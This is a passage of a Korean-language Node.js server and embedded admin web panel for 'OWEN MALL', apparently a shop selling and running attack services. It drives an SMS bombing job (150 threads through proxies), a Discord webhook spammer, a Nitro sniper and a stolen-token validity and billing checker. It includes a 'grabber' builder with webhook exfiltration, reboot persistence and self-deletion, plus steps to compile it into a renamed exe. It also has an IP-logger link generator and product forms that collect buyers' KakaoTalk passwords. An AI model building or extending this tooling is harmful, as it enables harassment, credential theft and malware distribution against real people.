    jobLog('nitro', '[-] 워커 오류: ' + e.message);
    const j = state.jobs.get('nitro'); if (j) j.running = false;
  });
  res.json({ ok: true, status: 'started' });
});

app.post('/api/job/token/start', adminAuth, (req, res) => {
  if (isJobRunning('token')) return res.status(400).json({ error: '이미 실행중' });
  const b = req.body || {};
  const tokens = String(b.tokens || '').split(/\r?\n/).map(s => {
    let t = s.trim();
    if (t.toLowerCase().startsWith('bearer ')) t = t.slice(7).trim();
    return t;
  }).filter(Boolean);
  if (!tokens.length) return res.status(400).json({ error: '토큰 없음' });
  const billing = !!b.billing;

  const runId = crypto.randomBytes(8).toString('hex');
  state.tokRunId = runId;
  state.tokValid = 0; state.tokInvalid = 0;
  state.logs.token.length = 0; state.logSeq.token = 0;
  state.jobs.set('token', { running: true, stop: false, started: Date.now() });
  jobLog('token', '[*] ' + tokens.length + '개 검사 시작');
  ensureKeepalive();
  tokWorker(runId, tokens, billing).catch(e => {
    jobLog('token', '[-] 워커 오류: ' + e.message);
    const j = state.jobs.get('token'); if (j) j.running = false;
  });
  res.json({ ok: true, status: 'started' });
});

app.post('/api/job/:kind/stop', adminAuth, (req, res) => {
  const kind = req.params.kind;
  if (!['sms', 'webhook', 'nitro', 'token'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  const job = state.jobs.get(kind);
  if (job) {
    job.running = false;
    job.stop = true;
  }
  if (kind === 'sms') state.smsRunId = '';
  if (kind === 'webhook') state.whRunId = '';
  if (kind === 'nitro') state.nitroRunId = '';
  if (kind === 'token') state.tokRunId = '';
  jobLog(kind, '[*] 중지');
  res.json({ ok: true });
});

app.get('/api/job/:kind/log', adminAuth, (req, res) => {
  const kind = req.params.kind;
  if (!state.logs[kind]) return res.status(400).json({ error: 'bad kind' });
  res.json(logsSince(kind, 0));
});

app.delete('/api/job/:kind/log', adminAuth, (req, res) => {
  const kind = req.params.kind;
  if (state.logs[kind]) state.logs[kind] = [];
  res.json({ ok: true });
});

app.get('/api/job/status', adminAuth, (req, res) => {
  const since = {};
  for (const k of ['sms', 'webhook', 'nitro', 'token']) {
    since[k] = Number(req.query['since_' + k]) || 0;
  }
  res.json({
    sms: {
      running: isJobRunning('sms'),
      sent: state.smsSent, fail: state.smsFail,
      logs: logsSince('sms', since.sms), seq: state.logSeq.sms
    },
    webhook: {
      running: isJobRunning('webhook'),
      sent: state.whSent, fail: state.whFail,
      logs: logsSince('webhook', since.webhook), seq: state.logSeq.webhook
    },
    nitro: {
      running: isJobRunning('nitro'),
      logs: logsSince('nitro', since.nitro), seq: state.logSeq.nitro
    },
    token: {
      running: isJobRunning('token'),
      valid: state.tokValid, invalid: state.tokInvalid,
      logs: logsSince('token', since.token), seq: state.logSeq.token
    }
  });
});

app.get('/health', (req, res) => res.json({ status: 'ok', uptime: process.uptime() }));

/* ── 프론트엔드 ── */
const HTML = [
  '<!DOCTYPE html>',
  '<html lang="ko">',
  '<head>',
  '<meta charset="UTF-8">',
  '<meta name="viewport" content="width=device-width, initial-scale=1.0">',
  '<title>OWEN MALL</title>',
  '<style>',
  ' :root{',
  ' --bg:#06070a;',
  ' --bg2:#0b0d12;',
  ' --panel:rgba(17,20,26,.78);',
  ' --panel-solid:#11141a;',
  ' --border:#1c222c;',
  ' --border-hi:#2b3341;',
  ' --text:#e9edf4;',
  ' --muted:#7c8798;',
  ' --muted2:#5c6779;',
  ' --accent:#8a6bff;',
  ' --accent-2:#5b7cfa;',
  ' --ok:#3ee08f;',
  ' --err:#ff5c6c;',
  ' --grad:linear-gradient(135deg,#8a6bff 0%,#5b7cfa 55%,#4ec0ff 100%);',
  ' }',
  ' *{box-sizing:border-box}',
  ' html,body{height:100%}',
  ' body{',
  ' margin:0;',
  ' background:',
  ' radial-gradient(1200px 600px at 15% -10%, rgba(138,107,255,.16), transparent 55%),',
  ' radial-gradient(900px 500px at 100% 0%, rgba(78,192,255,.12), transparent 50%),',
  ' radial-gradient(700px 500px at 50% 120%, rgba(91,124,250,.10), transparent 60%),',
  ' var(--bg);',
  ' color:var(--text);',
  ' font-family:system-ui,-apple-system,"Segoe UI","Inter",sans-serif;',
  ' font-size:14px;',
  ' line-height:1.5;',
  ' -webkit-font-smoothing:antialiased;',
  ' }',
  ' ::selection{background:rgba(138,107,255,.4)}',
  ' header{',
  ' position:sticky;top:0;z-index:50;',
  ' display:flex;align-items:center;justify-content:space-between;',
  ' padding:14px 22px;',
  ' background:rgba(9,11,15,.72);',
  ' backdrop-filter:blur(14px);-webkit-backdrop-filter:blur(14px);',
  ' border-bottom:1px solid var(--border);',
  ' }',
  ' .brand{display:flex;align-items:center;gap:12px}',
  ' .logo{',
  ' width:30px;height:30px;border-radius:9px;',
  ' background:var(--grad);',
  ' box-shadow:0 0 24px rgba(138,107,255,.45);',
  ' display:grid;place-items:center;',
  ' font-weight:800;font-size:15px;color:#fff;',
  ' }',
  ' h1{font-size:15px;margin:0;letter-spacing:.4px;font-weight:700}',
  ' h1 .thin{font-weight:400;color:var(--muted);font-size:12px;margin-left:8px;letter-spacing:0}',
  ' .badge{font-size:12px;color:var(--muted)}',
  ' nav{',
  ' position:sticky;top:59px;z-index:40;',
  ' display:flex;flex-wrap:wrap;gap:4px;',
  ' padding:10px 22px;',
  ' background:rgba(9,11,15,.6);',
  ' backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);',
  ' border-bottom:1px solid var(--border);',
  ' }',
  ' nav button{',
  ' background:transparent;color:var(--muted);',
  ' border:1px solid transparent;',
  ' padding:7px 13px;border-radius:8px;cursor:pointer;',
  ' font-size:12.5px;font-weight:500;font-family:inherit;',
  ' transition:color .15s, background .15s, border-color .15s;',
  ' }',
  ' nav button:hover{color:var(--text);background:rgba(255,255,255,.04)}',
  ' nav button.active{',
  ' color:#fff;',
  ' background:linear-gradient(135deg,rgba(138,107,255,.22),rgba(91,124,250,.16));',
  ' border-color:rgba(138,107,255,.45);',
  ' box-shadow:0 0 20px rgba(138,107,255,.18);',
  ' }',
  ' main{padding:26px 22px 60px;max-width:1120px;margin:0 auto}',
  ' section{display:none;animation:fade .22s ease}',
  ' section.active{display:block}',
  ' @keyframes fade{from{opacity:0;transform:translateY(6px)}to{opacity:1;transform:none}}',
  ' h2.section-title{',
  ' font-size:13px;font-weight:600;letter-spacing:1.2px;text-transform:uppercase;',
  ' color:var(--muted);margin:0 0 16px;',
  ' }',
  ' .panel{',
  ' background:var(--panel);',
  ' border:1px solid var(--border);',
  ' border-radius:14px;padding:18px;margin-bottom:16px;',
  ' backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);',
  ' }',
  ' label{display:block;font-size:12px;color:var(--muted);margin-bottom:6px;font-weight:500;letter-spacing:.2px}',
  ' input,textarea{',
  ' width:100%;',
  ' background:#080a0e;',
  ' border:1px solid var(--border);',
  ' color:var(--text);',
  ' border-radius:9px;padding:10px 12px;',
  ' font-size:13px;font-family:inherit;',
  ' margin-bottom:12px;',
  ' transition:border-color .15s, box-shadow .15s;',
  ' }',
  ' input:focus,textarea:focus{',
  ' outline:none;border-color:rgba(138,107,255,.6);',
  ' box-shadow:0 0 0 3px rgba(138,107,255,.14);',
  ' }',
  ' input::placeholder,textarea::placeholder{color:var(--muted2)}',
  ' textarea{min-height:90px;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:12px;line-height:1.55}',
  ' input[type=checkbox],input[type=radio]{width:auto;padding:0;background:transparent;border:none;margin-bottom:0;accent-color:#8a6bff}',
  ' input[type=file]{padding:8px 10px}',
  ' button.primary{',
  ' background:var(--grad);color:#fff;border:none;',
  ' border-radius:9px;padding:10px 16px;cursor:pointer;',
  ' font-size:13px;font-weight:600;font-family:inherit;',
  ' box-shadow:0 6px 20px rgba(107,124,255,.28);',
  ' transition:transform .12s, box-shadow .15s, filter .15s;',
  ' }',
  ' button.primary:hover{filter:brightness(1.08);box-shadow:0 8px 26px rgba(107,124,255,.4)}',
  ' button.primary:active{transform:translateY(1px)}',
  ' button.secondary{',
  ' background:rgba(255,255,255,.03);color:var(--text);',
  ' border:1px solid var(--border-hi);',
  ' border-radius:9px;padding:9px 15px;cursor:pointer;',
  ' font-size:13px;font-weight:500;font-family:inherit;',
  ' transition:background .15s, border-color .15s;',
  ' }',
  ' button.secondary:hover{background:rgba(255,255,255,.07);border-color:rgba(138,107,255,.5)}',
  ' button.primary.sm,button.secondary.sm{padding:5px 10px;font-size:11.5px;border-radius:7px}',
  ' button:disabled{opacity:.35;cursor:not-allowed}',
  ' .row{display:flex;gap:10px;flex-wrap:wrap;align-items:center}',
  ' .stats{display:flex;gap:22px;margin:14px 0}',
  ' .stat{font-size:12px;color:var(--muted)}',
  ' .stat b{color:var(--text);display:block;font-size:20px;font-weight:700;letter-spacing:-.3px}',
  ' .log{',
  ' background:#05060a;',
  ' border:1px solid var(--border);',
  ' border-radius:10px;padding:12px;',
  ' font-family:ui-monospace,SFMono-Regular,Menlo,monospace;',
  ' font-size:12px;line-height:1.6;',
  ' max-height:280px;overflow-y:auto;',
  ' white-space:pre-wrap;color:#c8d0dd;',
  ' }',
  ' .log div{word-break:break-all}',
  ' .log::-webkit-scrollbar{width:8px}',
  ' .log::-webkit-scrollbar-thumb{background:#232a36;border-radius:4px}',
  ' .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(255px,1fr));gap:16px}',
  ' .card{',
  ' position:relative;',
  ' background:var(--panel-solid);',
  ' border:1px solid var(--border);',
  ' border-radius:14px;padding:18px;',
  ' transition:transform .18s, border-color .18s, box-shadow .18s;',
  ' overflow:hidden;',
  ' }',
  ' .card::before{',
  ' content:"";position:absolute;inset:0;',
  ' background:radial-gradient(400px 200px at 0% 0%, rgba(138,107,255,.10), transparent 60%);',
  ' opacity:0;transition:opacity .2s;pointer-events:none;',
  ' }',
  ' .card:hover{',
  ' transform:translateY(-3px);',
  ' border-color:rgba(138,107,255,.5);',
  ' box-shadow:0 14px 40px rgba(0,0,0,.5), 0 0 30px rgba(138,107,255,.12);',
  ' }',
  ' .card:hover::before{opacity:1}',
  ' .card h3{margin:0 0 10px;font-size:15px;font-weight:650;letter-spacing:-.1px}',
  ' .price{',
  ' display:inline-block;',
  ' background:rgba(138,107,255,.14);',
  ' color:#c9b9ff;',
  ' font-weight:700;font-size:13px;',
  ' padding:3px 10px;border-radius:20px;margin-bottom:10px;',
  ' border:1px solid rgba(138,107,255,.28);',
  ' }',
  ' .desc{color:var(--muted);font-size:12.5px;min-height:42px;margin-bottom:14px;line-height:1.55}',
  ' .card input{margin-bottom:8px}',
  ' .hidden{display:none}',
  ' .toast{',
  ' position:fixed;bottom:24px;right:24px;z-index:999;',
  ' background:var(--panel-solid);',
  ' border:1px solid var(--border-hi);',
  ' padding:12px 16px;border-radius:11px;font-size:13px;',
  ' box-shadow:0 14px 40px rgba(0,0,0,.55);',
  ' animation:slideIn .2s ease;',
  ' }',
  ' @keyframes slideIn{from{opacity:0;transform:translateY(10px)}to{opacity:1;transform:none}}',
  ' .toast.err{border-color:rgba(255,92,108,.55);color:var(--err)}',
  ' .toast.ok{border-color:rgba(62,224,143,.55);color:var(--ok)}',
  '</style>',
  '</head>',
  '<body>',
  '<header>',
  ' <div class="brand">',
  ' <div class="logo">O</div>',
  ' <h1>OWEN MALL<span class="thin">6767</span></h1>',
  ' </div>',
  ' <div class="row">',
  ' <span id="authStatus" class="badge">로그아웃됨</span>',
  ' <button id="logoutBtn" class="secondary sm hidden">로그아웃</button>',
  ' </div>',
  '</header>',
  '<nav id="tabs">',
  ' <button data-tab="shop">상점</button>',
  ' <button data-tab="login" class="active">로그인</button>',
  ' <button data-tab="orders" data-admin="1">주문관리</button>',
  ' <button data-tab="products" data-admin="1">상품관리</button>',
  ' <button data-tab="sms" data-admin="1">문자</button>',
  ' <button data-tab="webhook" data-admin="1">웹훅</button>',
  ' <button data-tab="nitro" data-admin="1">니트로</button>',
  ' <button data-tab="token" data-admin="1">토큰검사</button>',
  ' <button data-tab="grabber" data-admin="1">그랩퍼</button>',
  ' <button data-tab="ip" data-admin="1">IP Logger</button>',
  ' <button data-tab="accounts" data-admin="1">계정</button>',
  '</nav>',
  '<main>',
  ' <section id="tab-shop">',
  ' <h2 class="section-title">판매 상품</h2>',
  ' <div class="grid" id="productGrid"></div>',
  ' <div class="panel" style="margin-top:22px">',
  ' <label>구매 코드 조회 / 다운로드</label>',
  ' <div class="row">',
  ' <input id="codeInput" placeholder="CODE-XXXXXX" style="flex:1;margin-bottom:0">',
  ' <button class="primary" id="verifyBtn">코드 조회</button>',
  ' </div>',
  ' <div class="log hidden" id="verifyOut" style="margin-top:12px"></div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-login" class="active">',
  ' <div class="grid" style="grid-template-columns:repeat(auto-fit,minmax(300px,1fr))">',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">로그인</h2>',
  ' <label>아이디</label>',
  ' <input id="loginUser" placeholder="아이디">',
  ' <label>비밀번호</label>',
  ' <input id="loginPassword" type="password" placeholder="비밀번호">',
  ' <button class="primary" id="loginBtn">로그인</button>',
  ' </div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">회원가입</h2>',
  ' <label>아이디 (영문/숫자 3~24)</label>',
  ' <input id="signupUser" placeholder="아이디">',
  ' <label>비밀번호 (6자 이상)</label>',
  ' <input id="signupPass" type="password" placeholder="비밀번호">',
  ' <button class="secondary" id="signupBtn">회원가입</button>',
  ' </div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-orders">',
  ' <h2 class="section-title">주문 관리</h2>',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between;margin-bottom:10px">',
  ' <label style="margin:0">주문 목록</label>',
  ' <button class="secondary sm" id="refreshOrders">새로고침</button>',
  ' </div>',
  ' <div class="log" id="orderList">-</div>',
  ' </div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">첨부파일 업로드</h2>',
  ' <label>상품 id</label>',
  ' <input id="upId" placeholder="예: grabber">',
  ' <label>파일</label>',
  ' <input id="upFile" type="file">',
  ' <button class="primary" id="uploadBtn">업로드 후 상품에 연결</button>',
  ' <div class="log hidden" id="uploadOut" style="margin-top:12px"></div>',
  ' </div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">상품 추가</h2>',
  ' <div class="row">',
  ' <div style="flex:1;min-width:120px"><label>id</label><input id="npId" placeholder="id" style="margin-bottom:0"></div>',
  ' <div style="flex:2;min-width:160px"><label>이름</label><input id="npName" placeholder="이름" style="margin-bottom:0"></div>',
  ' <div style="flex:1;min-width:110px"><label>가격</label><input id="npPrice" type="number" placeholder="가격" style="margin-bottom:0"></div>',
  ' </div>',
  ' <div style="height:12px"></div>',
  ' <label>설명</label>',
  ' <input id="npDesc" placeholder="설명">',
  ' <label style="display:flex;align-items:center;gap:8px;margin-bottom:14px">',
  ' <input id="npReq" type="checkbox" style="width:auto;margin:0"> 카톡 계정 입력 받기',
  ' </label>',
  ' <button class="primary" id="addProductBtn">상품 등록</button>',
  ' </div>',
  ' </section>',
  ' <section id="tab-products">',
  ' <h2 class="section-title">상품 편집</h2>',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between;margin-bottom:12px">',
  ' <label style="margin:0">등록된 상품</label>',
  ' <button class="secondary sm" id="refreshProducts">새로고침</button>',
  ' </div>',
  ' <div id="productAdmin" class="log">-</div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-sms">',
  ' <h2 class="section-title">문자 폭탄</h2>',
  ' <div class="panel">',
  ' <label>Target 전화번호 (한 줄씩)</label>',
  ' <textarea id="smsTargets" placeholder="01012345678"></textarea>',
  ' <div class="row">',
  ' <div style="flex:1"><label>딜레이(ms)</label><input id="smsDelay" type="number" value="50"></div>',
  ' <div style="flex:1"><label>스레드</label><input id="smsThreads" type="number" value="150"></div>',
  ' <div style="flex:1"><label>실행 시간(시간, 0=무제한)</label><input id="smsHours" type="number" value="24"></div>',
  ' </div>',
  ' <label>Proxies (한 줄씩)</label>',
  ' <textarea id="smsProxies" placeholder="http://user:pass@host:port"></textarea>',
  ' <label>제외할 사이트 (쉼표 또는 공백)</label>',
  ' <input id="smsExclude" value="frip, fruitsfamily, goobneshop">',
  ' <div class="stats">',
  ' <div class="stat"><b id="smsOk">0</b>성공</div>',
  ' <div class="stat"><b id="smsFail">0</b>실패</div>',
  ' <div class="stat"><b id="smsTotal">0</b>합계</div>',
  ' </div>',
  ' <div class="row">',
  ' <button class="primary" data-start="sms">시작</button>',
  ' <button class="secondary" data-stop="sms" disabled>중지</button>',
  ' <button class="secondary" data-clear-log="sms">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>SMS Log</label><div class="log" id="smsLog"></div></div>',
  ' </section>',
  ' <section id="tab-webhook">',
  ' <h2 class="section-title">웹훅 스패머</h2>',
  ' <div class="panel">',
  ' <label>URLs (한 줄씩)</label><textarea id="whUrls"></textarea>',
  ' <label>메시지 (한 줄씩)</label><textarea id="whMessages">6767 오일업</textarea>',
  ' <div class="row">',
  ' <div style="flex:1"><label>횟수 (URL당)</label><input id="whCount" type="number" value="10"></div>',
  ' <div style="flex:1"><label>스레드</label><input id="whThreads" type="number" value="10"></div>',
  ' <div style="flex:1"><label style="display:flex;align-items:center;gap:8px;margin-bottom:6px"><input id="whEmbed" type="checkbox" style="width:auto;margin:0"> 임베드</label></div>',
  ' </div>',
  ' <div class="stats">',
  ' <div class="stat"><b id="whOk">0</b>성공</div>',
  ' <div class="stat"><b id="whFail">0</b>실패</div>',
  ' <div class="stat"><b id="whTotal">0</b>합계</div>',
  ' </div>',
  ' <div class="row">',
  ' <button class="primary" data-start="webhook">스팸</button>',
  ' <button class="secondary" data-stop="webhook" disabled>중지</button>',
  ' <button class="secondary" data-clear-log="webhook">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Webhook Log</label><div class="log" id="whLog"></div></div>',
  ' </section>',
  ' <section id="tab-nitro">',
  ' <h2 class="section-title">니트로 스나이퍼</h2>',
  ' <div class="panel">',
  ' <label>Tokens (한 줄씩)</label><textarea id="nitroTokens"></textarea>',
  ' <label>채널 IDs (한 줄씩)</label><textarea id="nitroChannels"></textarea>',
  ' <label>키워드 (비우면 니트로 자동)</label><input id="nitroKeyword">',
  ' <div class="row">',
  ' <button class="primary" data-start="nitro">켜기</button>',
  ' <button class="secondary" data-stop="nitro" disabled>끄기</button>',
  ' <button class="secondary" data-clear-log="nitro">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Nitro Log</label><div class="log" id="nitroLog"></div></div>',
  ' </section>',
  ' <section id="tab-token">',
  ' <h2 class="section-title">토큰검사</h2>',
  ' <div class="panel">',
  ' <label>Tokens (한 줄씩)</label><textarea id="tcTokens" style="min-height:140px"></textarea>',
  ' <label style="display:flex;align-items:center;gap:8px;margin-bottom:14px">',
  ' <input id="tcPayment" type="checkbox" style="width:auto;margin:0"> 결제수단 확인',
  ' </label>',
  ' <div class="stats">',
  ' <div class="stat"><b id="tokOk">0</b>유효</div>',
  ' <div class="stat"><b id="tokFail">0</b>무효</div>',
  ' <div class="stat"><b id="tokTotal">0</b>합계</div>',
  ' </div>',
  ' <div class="row">',
  ' <button class="primary" data-start="token">검사</button>',
  ' <button class="secondary" data-stop="token" disabled>중지</button>',
  ' <button class="secondary" data-clear-log="token">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Token Log</label><div class="log" id="tokenLog"></div></div>',
  ' </section>',
  ' <section id="tab-grabber">',
  ' <h2 class="section-title">그랩퍼 빌드</h2>',
  ' <div class="panel">',
  ' <label>디스코드 웹훅 주소</label><input id="grabberWebhook" placeholder="https://discord.com/api/webhooks/...">',
  ' <label>파일 이름</label><input id="grabberName" value="grabber">',
  ' <label style="display:flex;align-items:center;gap:8px;margin-bottom:10px"><input id="grabberPersist" type="checkbox" style="width:auto;margin:0"> 재부팅 시 자동 실행</label>',
  ' <label style="display:flex;align-items:center;gap:8px;margin-bottom:14px"><input id="grabberSelfDelete" type="checkbox" style="width:auto;margin:0"> 실행 후 자동 삭제</label>',
  ' <button class="primary" id="grabberBuild">파일 만들기 (grabber.cpp)</button>',
  ' </div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:12px">사용 안내</h2>',
  ' <div class="log">1. 주소 넣기',
  '2. 파일 만들기 → grabber.cpp 다운로드',
  '3. 깃허브 저장소에 올리기',
  '4. Actions → 1분 후 exe 다운로드',
  '5. 이름 바꿔서 사용</div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-ip">',
  ' <h2 class="section-title">IP Logger</h2>',
  ' <div class="panel">',
  ' <label>이동할 URL</label><input id="ipUrl" placeholder="https://...">',
  ' <label>알림 웹훅</label><input id="ipWebhook" placeholder="https://discord.com/api/webhooks/...">',
  ' <button class="primary" id="ipCreate">생성</button>',
  ' </div>',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between;margin-bottom:12px">',
  ' <label style="margin:0">링크 목록</label>',
  ' <div class="row">',
  ' <button class="secondary sm" id="ipRefresh">새로고침</button>',
  ' <button class="secondary sm" id="ipClear">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="stats"><div class="stat"><b id="ipTotal">0</b>총 방문</div></div>',
  ' <div class="log" id="ipList">-</div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-accounts">',
  ' <h2 class="section-title">계정 관리</h2>',
  ' <div class="panel"><label>계정 목록</label><div class="log" id="acctList">로그인 필요</div></div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">새 관리자 계정</h2>',
  ' <div class="row">',
  ' <div style="flex:1;min-width:120px"><label>아이디</label><input id="newAcctUser" placeholder="아이디" style="margin-bottom:0"></div>',
  ' <div style="flex:1;min-width:120px"><label>비밀번호</label><input id="newAcctPass" placeholder="비밀번호" style="margin-bottom:0"></div>',
  ' <div style="flex:1;min-width:110px"><label>권한</label><input id="newAcctRole" placeholder="admin / owner" value="admin" style="margin-bottom:0"></div>',
  ' </div>',
  ' <div style="height:14px"></div>',
  ' <button class="primary" id="createAcctBtn">계정 생성</button>',
  ' </div>',
  ' <div class="panel">',
  ' <h2 class="section-title" style="margin-bottom:14px">비밀번호 변경</h2>',
  ' <div class="row">',
  ' <div style="flex:1;min-width:140px"><label>아이디</label><input id="chgUser" placeholder="아이디" style="margin-bottom:0"></div>',
  ' <div style="flex:1;min-width:140px"><label>새 비밀번호</label><input id="chgPass" placeholder="새 비밀번호" style="margin-bottom:0"></div>',
  ' </div>',
  ' <div style="height:14px"></div>',
  ' <button class="secondary" id="changePassBtn">변경</button>',
  ' </div>',
  ' <div class="panel"><label>자동화 키</label><div class="log" id="autoKeys">로그인 필요</div></div>',
  ' </section>',
  '</main>',
  '<div id="toast" class="toast hidden"></div>',
  '<script>',
  'let adminToken = sessionStorage.getItem("adminToken") || "";',
  'let adminRole = sessionStorage.getItem("adminRole") || "";',
  'function toast(msg, ok) {',
  ' const t = document.getElementById("toast");',
  ' t.textContent = msg;',
  ' t.className = "toast " + (ok === false ? "err" : "ok");',
  ' t.classList.remove("hidden");',
  ' clearTimeout(t._t);',
  ' t._t = setTimeout(function () { t.classList.add("hidden"); }, 3000);',
  '}',
  'function applyRole(role) {',
  ' const isAdm = role === "owner" || role === "admin";',
  ' document.querySelectorAll("nav button").forEach(function (b) {',
  ' if (b.dataset.admin === "1") b.classList.toggle("hidden", !isAdm);',
  ' });',
  '}',
  'async function api(path, opts) {',
  ' opts = opts || {};',
  ' const headers = Object.assign({ "Content-Type": "application/json" }, opts.headers || {});',
  ' if (adminToken) headers["x-admin-token"] = adminToken;',
  ' const res = await fetch(path, Object.assign({}, opts, { headers: headers }));',
  ' if (res.status === 401 && adminToken) {',
  ' adminToken = "";',
  ' adminRole = "";',
  ' sessionStorage.removeItem("adminToken");',
  ' sessionStorage.removeItem("adminRole");',
  ' setAuthUI(false);',
  ' applyRole("");',
  ' switchTab("login");',
  ' throw new Error("세션 만료 — 다시 로그인");',
  ' }',
  ' const ct = res.headers.get("content-type") || "";',
  ' if (!res.ok) throw new Error(res.status + " " + await res.text());',
  ' if (ct.indexOf("json") === -1) throw new Error(res.status + " non-json response");',
  ' return res.json();',
  '}',
  'function setAuthUI(on) {',
  ' document.getElementById("authStatus").textContent = on ? "로그인됨" : "로그아웃됨";',
  ' document.getElementById("logoutBtn").classList.toggle("hidden", !on);',
  '}',
  'function switchTab(tab) {',
  ' document.querySelectorAll("section").forEach(function (s) { s.classList.remove("active"); });',
  ' document.querySelectorAll("nav button").forEach(function (b) { b.classList.remove("active"); });',
  ' const sec = document.getElementById("tab-" + tab);',
  ' if (sec) sec.classList.add("active");',
  ' document.querySelectorAll("nav button").forEach(function (b) {',
  ' if (b.dataset.tab === tab) b.classList.add("active");',
  ' });',
  ' if (tab === "orders") refreshOrders();',
  ' if (tab === "products") refreshProductAdmin();',
  ' if (tab === "ip") refreshLinks();',
  ' if (tab === "accounts") refreshAccounts();',
  ' if (tab === "shop") loadProducts();',
  '}',
  'document.querySelectorAll("nav button").forEach(function (b) {',
  ' b.addEventListener("click", function () { switchTab(b.dataset.tab); });',
  '});',
  'async function loadProducts() {',
  ' try {',
  ' const list = await api("/api/products");',
  ' const g = document.getElementById("productGrid");',
  ' g.replaceChildren();',
  ' list.forEach(function (p) {',
  ' const c = document.createElement("div");',
  ' c.className = "card";',
  ' const h = document.createElement("h3");',
  ' h.textContent = p.name;',
  ' const pr = document.createElement("div");',
  ' pr.className = "price";',
  ' pr.textContent = p.price.toLocaleString() + "원";',
  ' const d = document.createElement("div");',
  ' d.className = "desc";',
  ' d.textContent = p.desc;',
  ' c.append(h, pr, d);',
  ' let kid = null; let kpw = null; let knote = null;',
  ' if (p.requiresAccount) {',
  ' kid = document.createElement("input"); kid.placeholder = "카톡 아이디";',
  ' kpw = document.createElement("input"); kpw.placeholder = "카톡 비밀번호"; kpw.type = "password";',
  ' knote = document.createElement("input"); knote.placeholder = "요청 메모 (선택)";',
  ' c.append(kid, kpw, knote);',
  ' }',
  ' const b = document.createElement("button");',
  ' b.className = "primary";',
  ' b.textContent = "구매 코드 발급";',
  ' b.onclick = async function () {',
  ' try {',
  ' const body = { productId: p.id };',
  ' if (p.requiresAccount) {',
  ' body.kakaoId = kid.value.trim();',
  ' body.kakaoPw = kpw.value.trim();',
  ' body.note = knote.value.trim();',
  ' if (!body.kakaoId || !body.kakaoPw) { toast("카톡 아이디/비번을 넣어", false); return; }',
  ' }',
  ' const o = await api("/api/order", { method: "POST", body: JSON.stringify(body) });',
  ' alert("주문번호: " + o.orderId + "\\n구매코드: " + o.code + "\\n\\n입금 후 관리자가 확인하면 운영이 시작됩니다.");',
  ' document.getElementById("codeInput").value = o.code;',
  ' toast("코드 발급 완료");',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' c.appendChild(b);',
  ' g.appendChild(c);',
  ' });',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("verifyBtn").addEventListener("click", async function () {',
  ' const code = document.getElementById("codeInput").value.trim();',
  ' const out = document.getElementById("verifyOut");',
  ' out.classList.remove("hidden");',
  ' try {',
  ' const d = await api("/api/order/verify", { method: "POST", body: JSON.stringify({ code: code }) });',
  ' if (d.status !== "paid") { out.textContent = "상태: 입금 확인 대기중"; return; }',
  ' const wrap = document.createElement("div");',
  ' wrap.style.display = "flex"; wrap.style.gap = "8px"; wrap.style.marginTop = "10px";',
  ' const inp = document.createElement("input");',
  ' inp.placeholder = "잠금키"; inp.style.flex = "1"; inp.style.marginBottom = "0";',
  ' const btn = document.createElement("button");',
  ' btn.className = "primary"; btn.textContent = "다운로드";',
  ' btn.onclick = async function () {',
  ' const key = inp.value.trim();',
  ' if (!key) { toast("잠금키를 입력해", false); return; }',
  ' try {',
  ' const res = await fetch(d.downloadUrl, { headers: { "x-unlock-key": key } });',
  ' if (!res.ok) { toast("잠금키 불일치", false); return; }',
  ' const blob = await res.blob();',
  ' const url = URL.createObjectURL(blob);',
  ' const a = document.createElement("a");',
  ' a.href = url; a.download = d.fileName;',
  ' document.body.appendChild(a); a.click(); a.remove(); URL.revokeObjectURL(url);',
  ' toast("다운로드 완료: " + d.fileName);',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' wrap.append(inp, btn);',
  ' out.replaceChildren(document.createTextNode("파일: " + d.fileName), wrap);',
  ' } catch (e) { out.textContent = e.message; }',
  '});',
  'document.getElementById("loginBtn").addEventListener("click", async function () {',
  ' try {',
  ' const username = document.getElementById("loginUser").value.trim();',
  ' const password = document.getElementById("loginPassword").value.trim();',
  ' const r = await api("/api/login", { method: "POST", body: JSON.stringify({ username: username, password: password }) });',
  ' adminToken = r.token; adminRole = r.role;',
  ' sessionStorage.setItem("adminToken", adminToken);',
  ' sessionStorage.setItem("adminRole", adminRole);',
  ' setAuthUI(true); applyRole(adminRole);',
  ' switchTab("shop");',
  ' toast("로그인 성공: " + r.username);',
  ' pollStatus();',
  ' } catch (e) { toast("실패: " + e.message, false); }',
  '});',
  'document.getElementById("signupBtn").addEventListener("click", async function () {',
  ' try {',
  ' const username = document.getElementById("signupUser").value.trim();',
  ' const password = document.getElementById("signupPass").value.trim();',
  ' const r = await api("/api/signup", { method: "POST", body: JSON.stringify({ username: username, password: password }) });',
  ' adminToken = r.token; adminRole = r.role;',
  ' sessionStorage.setItem("adminToken", adminToken);',
  ' sessionStorage.setItem("adminRole", adminRole);',
  ' setAuthUI(true); applyRole(adminRole);',
  ' switchTab("shop");',
  ' toast("회원가입 완료: " + r.username);',
  ' } catch (e) { toast("실패: " + e.message, false); }',
  '});',
